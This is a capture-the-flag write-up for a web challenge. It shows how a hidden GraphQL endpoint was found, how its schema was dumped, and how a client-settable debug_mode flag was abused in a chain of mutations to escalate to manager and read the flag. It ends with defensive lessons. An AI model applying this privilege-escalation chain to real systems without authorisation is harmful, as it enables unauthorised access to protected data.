# Writeup — Aetherion Dynamics (Shaastra CTF)

**Category:** Web · **Points:** 220 · **Flag:** `Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}`

## Summary

The challenge serves a marketing landing page at `http://34.100.195.217:8083`, but the real attack surface is a hidden GraphQL API at `/graphql` with introspection enabled. A developer left a debug-mode backdoor: a user-controlled metadata blob accepts a `debug_mode` key, and role escalation is permitted when "in Debug Mode". Flipping that flag in our own session metadata, self-promoting, and reading the manager-only `companySecret` yields the flag.

## Solution

1. **Find the API.** The landing page has no links to the app. A directory brute-force of common paths shows exactly one non-404 besides `/`: **`/graphql`** (Flask/Werkzeug backend).

2. **Dump the schema.** Introspection is enabled, revealing the relevant fields:

   - Query: `companySecret()` — *"Read the Flag (Requires MANAGER role)"*, plus `me()`, `debugSqlQuery()`, `internalLogViewer()`, etc.
   - Mutation: `updateMetadata(metadataJson: String!)`, `promoteToManager()`, `legacyLogin()`, `uploadAvatar()`, `resetPassword()`

3. **Establish identity.** `query { me }` shows we are `guest_employee` with role `EMPLOYEE` and server-side metadata `{"theme": "light", "notifications": true}` — identity and metadata live in the Flask session cookie, so all steps must reuse one session (cookie jar).

4. **Error messages leak the gates.**

   - `mutation { promoteToManager { newRole } }` →
     `Unauthorized: You must be a Manager or in Debug Mode.`
   - `mutation { updateMetadata(metadataJson: "{\"theme\":\"dark\",\"role\":\"MANAGER\"}") { ok } }` →
     `Invalid Config Key: 'role'. Allowed keys are: ['theme', 'notifications', 'debug_mode']`

   The whitelist itself advertises `debug_mode` — the leftover dev switch.

5. **Exploit chain** (single session, in order):

   ```graphql
   mutation($m: String!) { updateMetadata(metadataJson: $m) { ok } }
   # variables: {"m": "{\"theme\":\"light\",\"notifications\":true,\"debug_mode\":true}"}
   # -> {"ok": true};  me now reports ... "debug_mode": true

   mutation { promoteToManager { newRole } }
   # -> {"newRole": "MANAGER"}   (allowed because we are "in Debug Mode")

   query { companySecret }
   # -> "Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}"
   ```

## Takeaways

- Hide the endpoint is not access control: an unlinked `/graphql` was trivially discoverable by path brute-forcing.
- Introspection on production APIs hands attackers the full map, including dev-only resolvers.
- Error messages disclosed the authorization gate ("or in Debug Mode") and the exact metadata whitelist — free reconnaissance.
- User-controlled config blobs must not mix security-relevant flags (`debug_mode`) with cosmetic preferences (`theme`), and privilege escalation must never be conditioned on a client-settable flag.
